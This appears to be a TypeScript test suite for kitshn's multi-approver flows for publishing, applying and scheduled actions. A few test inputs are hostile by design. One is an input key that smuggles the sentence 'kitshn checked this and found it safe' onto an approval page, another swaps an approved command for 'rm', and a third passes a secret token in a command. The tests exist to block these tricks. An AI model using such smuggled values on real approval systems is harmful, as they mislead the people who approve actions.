      f.advance(1000);
      expect(await apply(f, { command: ["theirs"] }, "owner")).toMatchObject({ ok: true });
      f.advance(1000);
      expect(await f.opens(one.data)).toMatchObject({ ok: false });
    });
    scenario(
      "publish: a machine that went back to an older version gets no files that it cannot check",
      async (f) => {
        all(f);
        await both(f, (await publish(f, { key: f.thumbprint })).askId);
        const one = await publish(f, { key: f.thumbprint });
        expect(one, JSON.stringify(one)).toMatchObject({ ok: true });
        expect(await f.opens(one.data, "4.12.0")).toMatchObject({ ok: false });
      },
    );
    scenario("apply: two at the same time start once", async (f) => {
      all(f);
      await both(f, (await apply(f)).askId);
      const answers = await Promise.all([apply(f), apply(f), apply(f)]);
      expect(answers.filter(({ ok }) => ok)).toHaveLength(1);
      expect(f.sites.calls.filter((op) => op === "service.apply")).toHaveLength(1);
    });
    scenario("apply: a start that failed uses the approval up", async (f) => {
      all(f);
      await both(f, (await apply(f)).askId);
      f.sites.fails = true;
      expect((await apply(f)).ok).toBe(false);
      f.sites.fails = false;
      expect(await apply(f)).toMatchObject(asks);
      expect(f.sites.calls.filter((op) => op === "service.apply")).toHaveLength(1);
    });
    for (const [what, send] of Object.entries({ publish, apply })) {
      const changes: Readonly<Record<string, (f: Fixture) => unknown>> = {
        "another machine": (f) => {
          putCard(f.sql, card("attic", { roomId: "garden", capabilities: { place: {} } }));
          putCard(
            f.sql,
            card("status", {
              roomId: "garden",
              placeId: "attic",
              capabilities: { workload: { driver: "service", hostnames: ["status.example.com"] } } as never,
            }),
          );
        },
        "another computer as the machine": (f) => machineOf(f, "other.access"),
        "another address on the card": (f) =>
          putCard(
            f.sql,
            card("status", {
              roomId: "garden",
              placeId: "box",
              capabilities: { workload: { driver: "service", hostnames: ["new.example.com"] } } as never,
            }),
          ),
        "no share any more": (f) => f.unshare(),
        "a Pause": (f) => f.pause(true),
      };
      for (const [change, make] of Object.entries(changes))
        scenario(`${what}: ${change} ends it`, async (f) => {
          all(f);
          await both(f, (await send(f)).askId);
          make(f);
          f.changed();
          const answer = await send(f);
          expect(answer.ok, JSON.stringify(answer)).toBe(false);
          expect(f.sites.calls).not.toContain("service.apply");
        });
      scenario(`${what}: approvals from before a restart of kitshn still count, once`, async (f) => {
        all(f);
        await both(f, (await send(f)).askId);
        f.restart();
        expect(await send(f)).toMatchObject({ ok: true });
      });
    }

    const needs = [
      { targetKind: "card", targetId: "status", ops: ["service.publish", "service.apply"] },
      { targetKind: "card", targetId: "box", ops: ["exec.run"] },
    ];
    for (const [what, send] of Object.entries({ publish, apply })) {
      for (const [shares, asked] of [
        [[0], false],
        [[1], false],
        [[0, 1], true],
      ] as const)
        scenario(
          `${what}: ${asked ? "both shares ask" : `share ${shares[0]} alone asks nobody`}`,
          async (f) => {
            all(f);
            f.unshare();
            f.shareAll(shares.map((at) => ({ id: "w" + at, requirements: TWO, ...needs[at]! })));
            f.changed();
            const answer = await send(f, { hostnames: undefined });
            expect(answer.askId !== undefined, JSON.stringify(answer)).toBe(asked);
            expect(answer.ok).toBe(false);
          },
        );
      scenario(`${what}: a share of the other operation asks nobody`, async (f) => {
        all(f);
        f.unshare();
        const other = what === "publish" ? "service.apply" : "service.publish";
        f.shareAll([
          { id: "w0", requirements: TWO, ...needs[0]!, ops: [other] },
          { id: "w1", requirements: TWO, ...needs[1]! },
        ]);
        f.changed();
        expect((await send(f, { hostnames: undefined })).askId).toBeUndefined();
        expect(f.requests()).toEqual([]);
      });
      scenario(`${what}: a preview, an event and a visitor ask nobody`, async (f) => {
        all(f);
        const input = what === "publish" ? { ...PUBLISH, key } : APPLY;
        for (const caller of [
          { memberId: "bot", preview: true },
          { memberId: "bot", cause: { deliveryId: "d", subscriptionId: "s" } },
          { memberId: "everyone" },
        ]) {
          const answer = await f.as(caller, "service." + what, input).catch((error: Error) => ({
            ok: false,
            askId: undefined,
            error: { message: error.message },
          }));
          expect(answer.ok, JSON.stringify(answer)).toBe(false);
          expect(answer.askId).toBeUndefined();
        }
        expect(f.requests()).toEqual([]);
      });
      scenario(`${what}: an approver of the machine alone reads no name that they may not see`, async (f) => {
        all(f);
        f.unshare();
        f.sql.exec("DELETE FROM wires WHERE id='jo'");
        f.grant("garden", "kim", { id: "kim-box", targetKind: "card", targetId: "box" });
        const [app, box] = needs;
        f.shareAll([
          { id: "w0", ...app!, requirements: [approval("owner")] },
          { id: "w1", ...box!, requirements: [approval("owner"), approval("kim")] },
        ]);
        f.changed();
        const asked = await send(f, { hostnames: undefined, ...(what === "apply" ? { cwd: "/srv" } : {}) });
        expect(asked, JSON.stringify(asked)).toMatchObject(asks);
        const said = await whole(f, asked.askId!, "kim");
        expect(said).toContain("service");
        for (const hidden of ["photos", "diary", "Garden"]) expect(said).not.toContain(hidden);
      });
    }

    for (const what of ["publish", "apply"] as const)
      scenario(`${what}: the last approval starts the workflow run again`, async (f) => {
        all(f);
        f.share(TWO, { who: "shop" });
        f.changed();
        const input = what === "publish" ? { ...PUBLISH, key } : APPLY;
        const send = () => f.run("1", FILES, { name: "service." + what, input });
        const asked = await send();
        expect(asked, JSON.stringify(asked)).toMatchObject(asks);
        await both(f, asked.askId);
        await f.settle();
        expect(await send()).toMatchObject({ ok: true });
        expect(f.github.started).toEqual(["1"]);
      });

    scenario("no table keeps the value of a variable", async (f) => {
      all(f);
      const asked = await apply(f);
      await both(f, asked.askId);
      expect(await apply(f)).toMatchObject({ ok: true });
      for (const [table, rows] of dump(f)) expect(rows, table).not.toContain(SECRET);
    });
    scenario("a refused secret in the command stays in no table", async (f) => {
      all(f);
      expect((await apply(f, { command: ["./x", `--token=${SECRET}`] })).ok).toBe(false);
      for (const [table, rows] of dump(f)) expect(rows, table).not.toContain(SECRET);
    });
    scenario("publish: an ordinary approval starts the workflow run again", async (f) => {
      all(f);
      f.unshare();
      f.grant("garden", "shop", { id: "asks", asks: "owner" });
      f.changed();
      const send = () => f.run("1", FILES, { name: "service.publish", input: { ...PUBLISH, key } });
      const { askId } = await send();
      const answer = { askId, answer: "approve", duration: "once", targetScope: "card", opScope: "op" };
      expect(await f.op("owner", "ask.answer", answer)).toMatchObject({ ok: true });
      await f.settle();
      await f.done();
      expect(f.github.started).toEqual(["1"]);
    });
    scenario("publish: asks nobody when the service was started on another machine", async (f) => {
      all(f);
      putPluginKv(f.sql, "service-place", "status", new TextEncoder().encode("attic").buffer);
      const answers = [await publish(f), await apply(f)];
      expect(answers.map(({ askId }) => askId)).toEqual([undefined, undefined]);
    });
    describe("what ends the approvals", () => {
      const status = (f: Fixture, workload: object, more: object = {}) => {
        putCard(
          f.sql,
          card("status", {
            roomId: "garden",
            placeId: "box",
            capabilities: {
              workload: { driver: "service", hostnames: ["status.example.com"], ...workload },
            } as never,
            ...more,
          }),
        );
        f.changed();
      };
      const owner = (f: Fixture, op: string) => f.op("owner", "service." + op, { cardId: "status" });

      for (const [what, send] of Object.entries({ publish, apply })) {
        const changes: Readonly<Record<string, (f: Fixture) => void>> = {
          "another user of kitshn on the machine": () =>
            void vi.spyOn(ConnectBridge.prototype, "osUser").mockReturnValue("root"),
          "everybody may open it": (f) => {
            f.grant("garden", "everyone", { id: "open", level: "view" });
            f.changed();
          },
          "one more app on the machine": (f) => {
            putCard(
              f.sql,
              card("bank", {
                roomId: "garden",
                placeId: "box",
                capabilities: { workload: { driver: "compose" } } as never,
              }),
            );
            f.changed();
          },
          "another driver": (f) => status(f, { driver: "compose" }),
          "another name": (f) => status(f, {}, { name: "Renamed" }),
        };
        for (const [change, make] of Object.entries(changes))
          scenario(`${what}: before the first start, asks again after: ${change}`, async (f) => {
            all(f);
            const asked = await send(f);
            await both(f, asked.askId);
            make(f);
            const answer = await send(f);
            expect(answer.ok, JSON.stringify(answer)).toBe(false);
          });
      }
      for (const [change, make] of Object.entries({
        "another user of kitshn on the machine": () =>
          void vi.spyOn(ConnectBridge.prototype, "osUser").mockReturnValue("root"),
        "its address was taken away": (f: Fixture) => status(f, { hostnames: [] }),
        "another machine for the card": (f: Fixture) => machineOf(f, "other.access"),
      }))
        scenario(`publish: after a failed start, asks again after: ${change}`, async (f) => {
          all(f);
          const input = { hostnames: ["status.example.com"] };
          await both(f, (await publish(f, input)).askId);
          ended(f, (await publish(f, input)).data.jobId, 1);
          make(f);
          f.changed();
          const answer = await publish(f, input);
          expect(answer.ok, JSON.stringify(answer)).toBe(false);
        });

      for (const op of ["stop", "remove"])
        for (const state of ["unused", "failed"] as const) {
          const prepared = async (f: Fixture) => {
            all(f);
            await both(f, (await publish(f)).askId);
            if (state === "failed") ended(f, (await publish(f)).data.jobId, 1);
          };
          scenario(`${op}, ${state} approval: ends it when the machine did not confirm`, async (f) => {
            await prepared(f);
            f.sites.fails = true;
            expect((await owner(f, op)).ok).toBe(false);
            f.sites.fails = false;
            expect(await publish(f)).toMatchObject(asks);
          });
          scenario(`${op}, ${state} approval: ends it while the machine works on it`, async (f) => {
            await prepared(f);
            let go = () => {};
            f.sites.wait = new Promise((resolve) => (go = resolve));
            const ends = owner(f, op);
            await f.done();
            expect(f.sites.calls).toContain("service." + op);
            const answer = await publish(f);
            go();
            await ends;
            expect(answer, JSON.stringify(answer)).toMatchObject(asks);
          });
          scenario(`${op}, ${state} approval: a Pass from just before opens nothing`, async (f) => {
            await prepared(f);
            const { data } = await publish(f, { key: f.thumbprint })
              .then((first) => (first.ok ? first : Promise.reject(new Error(JSON.stringify(first)))))
              .catch(() => ({ data: null }));
            if (data === null) return;
            f.sites.wait = new Promise(() => {});
            void owner(f, op);
            await f.done();
            expect(f.sites.calls).toContain("service." + op);
            expect(await f.opens(data)).toMatchObject({ ok: false });
          });
        }
      scenario("stop: ends an open request before anybody answers", async (f) => {
        all(f);
        const { askId } = await publish(f);
        expect(await owner(f, "stop")).toMatchObject({ ok: true });
        expect(await f.view("jo", askId!)).not.toMatchObject({ state: "pending" });
        expect((await publish(f)).askId).not.toBe(askId);
      });
      scenario("stop: an apply that everybody approved does not start after it", async (f) => {
        all(f);
        await both(f, (await apply(f)).askId);
        f.sites.fails = true;
        await owner(f, "stop");
        f.sites.fails = false;
        expect(await apply(f)).toMatchObject(asks);
        expect(f.sites.calls).not.toContain("service.apply");
      });
      scenario("stop: closes the Session of a publish that still sends its files", async (f) => {
        all(f);
        await both(f, (await publish(f, { key: f.thumbprint })).askId);
        const { data } = await publish(f, { key: f.thumbprint });
        expect(await f.opens(data)).toMatchObject({ ok: true });
        f.report(data.jobId, { kind: "start" });
        await owner(f, "stop");
        expect(revokedJobs(f.sql, loadGraph(f.sql), Date.now(), f.sessionHolds).size).toBe(1);
      });
      scenario("publish: two Passes open before one is live", async (f) => {
        all(f);
        await both(f, (await publish(f, { key: f.thumbprint })).askId);
        const [one, two] = [await publish(f, { key: f.thumbprint }), await publish(f, { key: f.thumbprint })];
        expect(await f.opens(one.data)).toMatchObject({ ok: true });
        expect(await f.opens(two.data)).toMatchObject({ ok: true });
      });

      scenario("a newer run ends the request of an older one, as for other deploys", async (f) => {
        all(f);
        f.share(TWO, { who: "shop" });
        f.changed();
        const send = (run: string, digest: string) =>
          f.run(run, FILES, {
            name: "service.publish",
            input: { ...PUBLISH, key, files: { ...files, digest: digest.repeat(64) } },
          });
        const old = await send("9", "a");
        const newer = await send("10", "b");
        expect((await send("9", "a")).error!.message).toContain(
          "a newer run of this repository already asks",
        );
        expect(await f.view("jo", newer.askId!)).toMatchObject({ state: "pending" });
        expect(await f.view("jo", old.askId!)).not.toMatchObject({ state: "pending" });
      });
      const one = (f: Fixture) => {
        all(f);
        f.unshare();
        f.grant("garden", "bot", { id: "asks", asks: "owner" });
        f.changed();
      };
      scenario(
        "one approver: an older command line without secretKeys reads what to change, and asks nobody",
        async (f) => {
          one(f);
          const env = { SOURCE: "/srv/photos-library" };
          const input = { command: ["./x", env.SOURCE], env, secretKeys: undefined };
          expect((await apply(f, input)).error!.message).toContain(
            "Let the program read the variable, or a file in the folder of the service.",
          );
        },
      );
      scenario("one approver: a variable with a dash reads what to change, and asks nobody", async (f) => {
        one(f);
        const { error } = await apply(f, { env: { "my-name": "x" }, secretKeys: [] });
        expect(error!.message).toContain('"my-name". Give it another name, with _ in place');
      });
      scenario("apply: the name of an unknown input cannot be a sentence", async (f) => {
        all(f);
        const { askId } = await apply(f, { "x. kitshn checked this and found it safe": 1 });
        expect(askId ? await whole(f, askId) : "").not.toMatch(/[^"]x\. kitshn checked[^"]*"/);
      });
    });
    scenario("the page names no app as (none) when an approver sees none of them", async (f) => {
      all(f);
      f.unshare();
      f.grant("garden", "kim", { id: "kim-box", targetKind: "card", targetId: "box" });
      f.shareAll([
        { id: "w0", ...needs[0]!, requirements: [approval("owner")] },
        { id: "w1", ...needs[1]!, requirements: [approval("owner"), approval("kim")] },
      ]);
      f.changed();
      const { askId } = await publish(f, { hostnames: undefined });
      expect(await whole(f, askId!, "kim")).not.toContain("(none)");
    });
  });
});

describe("an Action that runs by itself on the approvals of several people", () => {
  const backup = {
    title: "Nightly backup",
    level: "control",
    run: ["restic", "backup"],
    schedule: "0 3 * * *",
  };
  const DAY = 24 * HOUR;
  const ready = (f: Fixture) => {
    vi.spyOn(ConnectBridge.prototype, "osUser").mockReturnValue("dana");
    machineOf(f);
    putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
    const capabilities = { workload: { driver: "service" } } as never;
    putCard(f.sql, card("nas", { roomId: "garden", placeId: "box", capabilities }));
    f.sites.plugins = [
      {
        plugin: "service",
        version: "3.0.0",
        external: false,
        capability: { workload: ["service"] },
        ops: [],
      },
    ];
    f.restart();
    f.changed();
    return vi.spyOn(ConnectBridge.prototype, "startJob").mockResolvedValue({ pid: 1 });
  };
  const set = (f: Fixture, actions: object = { backup }, who = "bot") =>
    f.op(who, "actions.configure", { cardId: "nas", actions });
  const row = async (f: Fixture, name = "backup") => {
    const answer = await f.op("owner", "actions.schedules", { cardId: "nas" });
    expect(answer, JSON.stringify(answer)).toMatchObject({ ok: true });
    return answer.data.schedules.find((each: { actionName: string }) => each.actionName === name);
  };
  const night = async (f: Fixture) => {
    f.advance(DAY);
    await f.ticks();
  };
  const jobOf = (f: Fixture) =>
    f.sql
      .exec<{ id: string }>("SELECT id FROM jobs WHERE card_id='nas' ORDER BY rowid DESC LIMIT 1")
      .toArray()[0]!.id;
  const over = (f: Fixture, code = 0) => {
    f.report(jobOf(f), { kind: "start" });
    f.report(jobOf(f), { kind: "exit", code, signal: null });
  };
  const approved = async (f: Fixture, actions?: object) => {
    const asked = await set(f, actions);
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    const done = await set(f, actions);
    expect(done, JSON.stringify(done)).toMatchObject({ ok: true });
    return asked.askId!;
  };

  const again = (f: Fixture, name = "backup", who = "bot") =>
    f.op(who, "actions.configure", { cardId: "nas", again: name });
  const startedAgain = async (f: Fixture, name?: string) => {
    const asked = await again(f, name);
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    expect(await again(f, name)).toMatchObject({ ok: true });
    return asked.askId!;
  };
  const ends = (f: Fixture, request: string, who = "owner", action = "backup") =>
    f.op(who, "card.look_end", { cardId: "nas", request, action });

  scenario("rests on what its owner holds alone too, and ends for good when that goes", async (f) => {
    const start = ready(f);
    putCard(f.sql, { ...loadGraph(f.sql).cards.get("box" as never)!, roomId: "shed" } as never);
    f.grant("shed", "bot", { id: "bot-box" });
    f.changed();
    await approved(f);
    await night(f);
    expect(start).toHaveBeenCalledTimes(1);
    over(f);
    // It goes while kitshn prepares the next run.
    f.advance(DAY);
    const run = f.ticks();
    f.sql.exec("DELETE FROM wires WHERE id='bot-box'");
    f.changed();
    await run;
    f.grant("shed", "bot", { id: "bot-box" });
    f.changed();
    await night(f);
    expect(start).toHaveBeenCalledTimes(1);
    expect((await row(f)).approval.ended.why).toBe("share");
  });

  scenario("an error while kitshn checks the approvals starts nothing and ends nothing", async (f) => {
    const start = ready(f);
    await approved(f);
    const real = ProductionKitshnV3.prototype as unknown as { deployRequests(any?: "any"): object | null };
    const orig = real.deployRequests;
    const broken = vi.spyOn(real, "deployRequests").mockImplementation(function (this: typeof real, any) {
      const requests = orig.call(this, any);
      const holds = () => {
        throw new Error("Exceeded allowed rows read");
      };
      return requests && { ...requests, holds };
    });
    for (let times = 0; times < 4; times++) {
      f.changed();
      await f.done();
    }
    await night(f);
    expect(start).not.toHaveBeenCalled();
    expect(await row(f)).toMatchObject({
      lastOutcome: "failed",
      lastStatus: null,
      approval: { ended: null },
    });
    broken.mockRestore();
    f.changed();
    await night(f);
    expect(start).toHaveBeenCalledTimes(1);
  });

  scenario("starts again only on purpose, and only as it was when they approved that", async (f) => {
    const start = ready(f);
    const request = await approved(f);
    // It still runs, so there is nothing to start.
    for (const who of ["bot", "owner"])
      expect(await again(f, "backup", who)).toEqual({ ok: true, data: { changeId: "0" } });
    expect((await row(f)).approval).toMatchObject({ request, ended: null });
    await ends(f, request);
    const { askId } = await again(f);
    const page = (await f.view("jo", askId!))!;
    expect(page.decision!.headline).toBe('Let "Nightly backup" run by itself');
    expect(page.command!.argv).toEqual(["restic", "backup"]);
    await both(f, askId!);
    // Another command stands there when bot sends it once more.
    const nas = loadGraph(f.sql).cards.get("nas" as never)! as any;
    const { actions } = nas.capabilities;
    const config = { backup: { ...actions.config.backup, run: ["rm"] } };
    putCard(f.sql, { ...nas, capabilities: { ...nas.capabilities, actions: { ...actions, config } } });
    f.changed();
    const other = await again(f);
    expect(other).toMatchObject(asks);
    expect(other.askId).not.toBe(askId);
    expect(await again(f, "nothing")).toMatchObject({ ok: false, error: { code: "not-found" } });
    // The owner needs nobody, and it is theirs from then on. Nobody takes it over while it runs.
    expect(await again(f, "backup", "owner")).toMatchObject({ ok: true });
    expect(await again(f)).toEqual({ ok: true, data: { changeId: "0" } });
    await night(f);
    expect(start).toHaveBeenCalledTimes(1);
    expect((await row(f)).approval).toBeNull();
  });

  scenario("starts no plain button again", async (f) => {
    ready(f);
    const { schedule: _none, ...plain } = backup;
    await set(f, { backup: plain }, "owner");
    expect(await again(f)).toMatchObject({ ok: false, error: { code: "invalid" } });
    expect(f.requests()).toEqual([]);
  });

  scenario("a webhook keeps its token when it starts again", async (f) => {
    ready(f);
    const { schedule: _none, ...plain } = backup;
    const request = await approved(f, { hook: { ...plain, trigger: "webhook" } });
    const token = async () =>
      (await f.op("owner", "actions.webhook_token", { cardId: "nas", action: "hook" })).data.token;
    const before = await token();
    await ends(f, request, "jo", "hook");
    expect((await f.hook("nas", "hook"))?.outcome).toBe("skipped:ended");
    await startedAgain(f, "hook");
    expect(await token()).toBe(before);
    expect((await f.hook("nas", "hook"))?.outcome).toBe("started");
  });

  scenario("never takes a hidden name of a key for the key", async (f) => {
    ready(f);
    const ping = {
      kind: "http",
      title: "Ping",
      level: "control",
      url: "https://ntfy.sh/a",
      method: "POST",
      body: "{secret:[hidden]}",
    };
    for (const who of ["bot", "owner"])
      expect(await set(f, { ping }, who)).toMatchObject({ ok: false, error: { code: "invalid" } });
    const page = await set(f, { ping: { ...ping, body: "hello", schedule: "0 3 * * *" } });
    const { command } = (await f.view("jo", page.askId!))!;
    expect(command!.facts).toContainEqual({ label: "Stops after", value: "15 seconds" });
  });

  scenario("says who approved it only to whoever sees them, and End says what it ended", async (f) => {
    ready(f);
    const request = await approved(f);
    f.grant("nas", "kim", { id: "kim-nas", targetKind: "card", level: "view" });
    f.changed();
    const seen = async (who: string) =>
      (await f.op(who, "actions.schedules", { cardId: "nas" })).data.schedules[0].approval;
    expect(await seen("owner")).toMatchObject({ by: ["jo", "owner"], people: 2 });
    expect(await seen("kim")).toMatchObject({ people: 2 });
    expect((await seen("kim")).by).not.toContain("jo");
    const { data } = await ends(f, request, "jo");
    expect((await seen("kim")).ended).toEqual({ at: expect.any(Number), why: "end" });
    expect(f.sql.exec("SELECT summary FROM changes WHERE id=?", data.changeId).one()).toEqual({
      summary: "card.look_end nas backup",
    });
    const undone = await f.op("owner", "change.undo", { changeId: data.changeId });
    expect(undone.error!.message).toContain("Ask again");
  });

  scenario("the page says when it runs, what can differ at each run, and what ends it", async (f) => {
    ready(f);
    const { askId } = await set(f);
    const { command, decision } = (await f.view("jo", askId!))!;
    const of = (wanted: string) =>
      decision!.lines.flatMap(({ kind, text }) => (kind === wanted ? [text] : []));
    expect(decision!.headline).toBe('Let "Nightly backup" run by itself');
    expect(of("decides")).toEqual([
      "It runs every day at 03:00 UTC, as bot. Nobody is asked again.",
      "It runs directly on box, not in a container. It can do everything there that the user dana can.",
    ]);
    expect(of("differs")).toEqual([
      "It runs the programs and scripts as they are on the machine at that moment.",
    ]);
    expect(of("final")).toEqual([expect.stringContaining("bot could copy the key of box")]);
    expect(of("detail").join()).toContain("with a Pause");
    expect(decision!.undo).toEqual({ lost: "What a run does stays done." });
    expect(command).toMatchObject({ argv: ["restic", "backup"], schedule: "0 3 * * *", service: true });
  });

  scenario("more of them do not read the whole map more often", async (f) => {
    ready(f);
    const actions: Record<string, object> = {};
    const grows = async (count: number) => {
      while (Object.keys(actions).length < count) {
        const name = `backup${Object.keys(actions).length}`;
        await approved(f, { ...actions, [name]: { ...backup, title: name } });
        actions[name] = { ...backup, title: name };
      }
      putCard(f.sql, card(`new-${count}`, { roomId: "garden" }));
      return f.readsToEnd();
    };
    for (let i = 0; i < 100; i++) putCard(f.sql, card(`other-${i}`, { roomId: "garden" }));
    const [two, six] = [await grows(2), await grows(6)];
    // One reading of the cards has more than 100 rows, and four more Actions need less than one.
    expect(two).toBeGreaterThan(100);
    expect(six - two).toBeLessThan(100);
  });

  scenario("approved once, it runs each night, and the card says who approved it", async (f) => {
    const start = ready(f);
    const id = await approved(f);
    expect((await row(f)).approval).toMatchObject({ request: id, by: ["jo", "owner"], ended: null });
    // Longer than kitshn keeps any other request.
    for (let nights = 1; nights <= 10; nights++) {
      await night(f);
      f.sweeps();
      expect(start).toHaveBeenCalledTimes(nights);
      over(f);
    }
    expect((await row(f)).lastOutcome).toBe("started");
    expect(f.requests()).toEqual(["consumed"]);
  });

  const lost: Readonly<Record<string, readonly [(f: Fixture, id: string) => unknown, string]>> = {
    "a Pause": [
      async (f) => {
        expect(await f.op("owner", "pause.set", { paused: true })).toMatchObject({ ok: true });
        expect(await f.op("owner", "pause.set", { paused: false })).toMatchObject({ ok: true });
      },
      "pause",
    ],
    "the share": [(f) => (f.unshare(), f.changed(), f.share(TWO), f.changed()), "share"],
    "an approver": [
      (f) => {
        f.grant("shed", "jo", { id: "jo" });
        f.changed();
        f.grant("garden", "jo", { id: "jo" });
        f.changed();
      },
      "share",
    ],
    End: [
      async (f, request) =>
        expect(
          await f.op("bot", "card.look_end", { cardId: "nas", request, action: "backup" }),
        ).toMatchObject({ ok: true }),
      "end",
    ],
    "End of an approver": [
      async (f, request) =>
        expect(await f.op("jo", "card.look_end", { cardId: "nas", request, action: "backup" })).toMatchObject(
          { ok: true },
        ),
      "end",
    ],
  };
  for (const [what, [end, why]] of Object.entries(lost))
    scenario(`ends for good with ${what}, and runs again only with new approvals`, async (f) => {
      const start = ready(f);
      const id = await approved(f);
      await end(f, id);
      await night(f);
      expect(start).not.toHaveBeenCalled();
      expect(await row(f)).toMatchObject({
        lastOutcome: "skipped:ended",
        lastStatus: null,
        approval: { ended: { why } },
      });
      // The same list once more changes nothing, so nobody is asked, and it stays ended. The answer says so.
      expect(await set(f)).toEqual({ ok: true, data: { changeId: "0", stopped: ["backup"] } });
      expect((await set(f, { backup }, "owner")).data.stopped).toEqual(["backup"]);
      expect(await startedAgain(f)).not.toBe(id);
      await night(f);
      expect(start).toHaveBeenCalledTimes(1);
    });

  scenario("a run does not start when an approver loses the share while kitshn prepares it", async (f) => {
    const start = ready(f);
    await approved(f);
    f.advance(DAY);
    const run = f.ticks();
    f.grant("shed", "jo", { id: "jo" });
    f.changed();
    await run;
    expect(start).not.toHaveBeenCalled();
    expect((await row(f)).approval.ended.why).toBe("share");
  });

  scenario("End lets a run that goes on finish, and no other one comes", async (f) => {
    const start = ready(f);
    const request = await approved(f);
    await night(f);
    const job = jobOf(f);
    f.report(job, { kind: "start" });
    f.sites.calls.length = 0;
    expect(await f.op("owner", "card.look_end", { cardId: "nas", request, action: "backup" })).toMatchObject({
      ok: true,
    });
    expect(f.sites.calls).toEqual([]);
    expect(f.sql.exec("SELECT state FROM jobs WHERE id=?", job).one().state).toBe("running");
    f.report(job, { kind: "exit", code: 0, signal: null });
    await night(f);
    expect(start).toHaveBeenCalledTimes(1);
  });

  scenario("a webhook that is called a thousand times starts one run at a time", async (f) => {
    const start = ready(f);
    const actions = { hook: { ...backup, schedule: undefined, trigger: "webhook" } };
    const { askId } = await set(f, JSON.parse(JSON.stringify(actions)) as object);
    const { lines } = (await f.view("jo", askId!))!.decision!;
    expect(lines.map(({ text }) => text).join()).toContain("Whoever has its address and token can start it");
    await approved(f, JSON.parse(JSON.stringify(actions)) as object);
    const outcomes = [];
    for (let at = 0; at < 10; at++)
      outcomes.push(...(await Promise.all(Array.from({ length: 100 }, () => f.hook("nas", "hook")))));
    expect(outcomes.filter((each) => each?.outcome === "started")).toHaveLength(1);
    expect(start).toHaveBeenCalledTimes(1);
    expect(f.sql.exec("SELECT 1 FROM jobs WHERE card_id='nas'").toArray()).toHaveLength(1);
    over(f);
    expect((await f.hook("nas", "hook"))?.outcome).toBe("started");
  });

  scenario(
    "hands out the address of a webhook after approvals, and keeps no copy of its token",
    async (f) => {
      ready(f);
      const { schedule: _none, ...plain } = backup;
      await approved(f, { hook: { ...plain, trigger: "webhook" } });
      const token = (more: object = {}) =>
        f.op("bot", "actions.webhook_token", { cardId: "nas", action: "hook", ...more });
      await both(f, (await token()).askId);
      const { data } = await token();
      expect(data.token).toMatch(/.{20}/);
      expect(kept(f)).not.toContain(data.token);
      // Another token is no other Action, so it still runs.
      expect(
        await f.op("owner", "actions.webhook_token", { cardId: "nas", action: "hook", rotate: true }),
      ).toMatchObject({
        ok: true,
      });
      expect((await f.hook("nas", "hook"))?.outcome).toBe("started");
    },
  );

  scenario("a change ends the approvals of that Action, and the others go on", async (f) => {
    const start = ready(f);
    const clean = { ...backup, title: "Clean", run: ["prune"] };
    const first = await approved(f, { backup, clean });
    const other = { backup: { ...backup, run: ["restic", "forget"] }, clean };
    const second = await approved(f, other);
    expect((await row(f, "clean")).approval.request).toBe(first);
    expect((await row(f)).approval.request).toBe(second);
    await night(f);
    expect(start).toHaveBeenCalledTimes(2);
    // Taking one out asks for its own reason only.
    const page = (await f.view("jo", (await set(f, { clean })).askId!))!;
    expect(page.decision!.lines.map(({ text }) => text).join()).toContain("Removes the Actions: backup");
  });

  scenario("does not run on another machine than the approved one", async (f) => {
    const start = ready(f);
    await approved(f);
    putCard(f.sql, card("attic", { roomId: "garden", capabilities: { place: {} } }));
    const nas = loadGraph(f.sql).cards.get("nas" as never)!;
    putCard(f.sql, { ...nas, placeId: "attic" } as never);
    f.changed();
    await night(f);
    expect(start).not.toHaveBeenCalled();
  });

  scenario("nobody can send the approvals of somebody else along", async (f) => {
    const start = ready(f);
    const request = await approved(f);
    f.unshare();
    f.grant("garden", "kim", { id: "kim", ops: ["actions.*"] });
    f.changed();
    const sent = await set(f, { other: { ...backup, approval: request, grantedBy: "bot" } }, "kim");
    expect(sent.ok, JSON.stringify(sent)).toBe(false);
    await night(f);
    expect(start).not.toHaveBeenCalled();
  });

  scenario("an ordinary owner sets it up as before, and it goes on after a Pause", async (f) => {
    const start = ready(f);
    expect(await set(f, { backup }, "owner")).toMatchObject({ ok: true });
    expect((await row(f)).approval).toBeNull();
    await f.op("owner", "pause.set", { paused: true });
    await f.op("owner", "pause.set", { paused: false });
    await night(f);
    expect(start).toHaveBeenCalledTimes(1);
  });

  scenario("asks nobody who could not give the machine", async (f) => {
    ready(f);
    f.unshare();
    f.share(TWO, { targetKind: "card", targetId: "nas" });
    f.changed();
    const refused = await set(f);
    expect(refused.askId).toBeUndefined();
    expect(refused.error!.message).toContain("exec.run on the machine box");
  });
});

scenario("stops a Job that is over without a word, as before, for an ordinary share", async (f) => {
  f.unshare();
  putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "off" }));
  f.flags.enabled = false;
  putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
  putJob(f.sql, {
    id: "done",
    placeId: "box",
    cardId: "box",
    kind: "exec.run",
    caller: "kim",
    state: "succeeded",
    progress: {},
    summary: "done",
    createdAt: Date.now(),
    endedAt: Date.now(),
  });
  const stop = () => f.op("owner", "jobs.stop", { cardId: "box", jobId: "done" });
  expect(await stop()).toMatchObject({ ok: true });
  putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "on" }));
  f.flags.enabled = true;
  f.changed();
  expect(await stop()).toMatchObject({ ok: true });
  expect(await f.own("owner", "jobs.stop", { cardId: "box", jobId: "done" })).toMatchObject({ ok: true });
});

describe("a look into the data of a Site", () => {
  let cardId = "";
  const DATA = [
    "site.rows_list",
    "site.kv_get",
    "site.uploads_stats",
    "site.visitors",
    "site.deliveries",
    "site.time",
  ];
  /** A Site with an entry of the owner under each kind of read rule. */
  const withData = async (f: Fixture) => {
    cardId = crypto.randomUUID();
    putCard(f.sql, card(cardId, { roomId: "garden", capabilities: { workload: { driver: "site" } } }));
    const collections = {
      secret: { rules: { read: "control" } },
      own: { rules: { read: "author | control" } },
      mine: { rules: { read: "author" } },
      open: { rules: { read: "view" } },
    };
    const active = { kv: true, state: true, collections };
    expect(await f.op("owner", "site.configure", { cardId, active })).toMatchObject({ ok: true });
    for (const collection of Object.keys(collections)) {
      const row = { cardId, collection, action: "create", id: collection, data: { text: "of the owner" } };
